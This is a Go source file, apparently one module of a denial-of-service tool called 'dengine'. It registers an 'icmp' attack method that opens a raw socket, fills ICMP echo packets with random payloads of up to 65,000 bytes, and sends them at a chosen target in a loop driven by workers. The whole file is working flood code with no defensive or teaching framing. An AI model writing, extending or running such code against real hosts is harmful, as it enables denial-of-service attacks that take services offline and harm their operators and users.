//go:build linux

package methods

import (
	"encoding/binary"
	"errors"
	"fmt"
	"math/rand/v2"
	"net"
	"sync"
	"syscall"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("icmp", true, func() engine.Attacker { return &ICMPFlood{} })
}

// ICMPFlood sends ICMP echo requests. It needs root or CAP_NET_RAW.
type ICMPFlood struct {
	dst       [4]byte
	payload   []byte
	fd        int
	closeOnce sync.Once
}

func (i *ICMPFlood) Setup(cfg *engine.Config) error {
	ip := net.ParseIP(netutil.ResolveHost(cfg.Target))
	if ip == nil {
		return fmt.Errorf("cannot resolve target %q", cfg.Target)
	}
	v4 := ip.To4()
	if v4 == nil {
		return errors.New("icmp method supports IPv4 targets only")
	}
	copy(i.dst[:], v4)

	size := clampInt(cfg.IntOpt("size", 1024), 0, 65000)
	i.payload = netutil.RandBytes(size)

	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_ICMP)
	if err != nil {
		return fmt.Errorf("raw socket failed (needs root or CAP_NET_RAW): %w", err)
	}
	_ = syscall.SetsockoptInt(fd, syscall.SOL_SOCKET, syscall.SO_SNDBUF, 4<<20)
	i.fd = fd
	return nil
}

func (i *ICMPFlood) packet() []byte {
	pkt := make([]byte, 8+len(i.payload))
	pkt[0] = 8 // echo request
	pkt[1] = 0
	binary.BigEndian.PutUint16(pkt[4:6], uint16(rand.IntN(65536))) // identifier
	binary.BigEndian.PutUint16(pkt[6:8], uint16(rand.IntN(65536))) // sequence
	copy(pkt[8:], i.payload)
	binary.BigEndian.PutUint16(pkt[2:4], netutil.Checksum(pkt))
	return pkt
}

func (i *ICMPFlood) Strike(wid int) (int, error) {
	pkt := i.packet()
	sa := &syscall.SockaddrInet4{Addr: i.dst}
	if err := syscall.Sendto(i.fd, pkt, 0, sa); err != nil {
		return 0, err
	}
	return len(pkt), nil
}

func (i *ICMPFlood) Close() {
	i.closeOnce.Do(func() {
		if i.fd > 0 {
			_ = syscall.Close(i.fd)
		}
	})
}
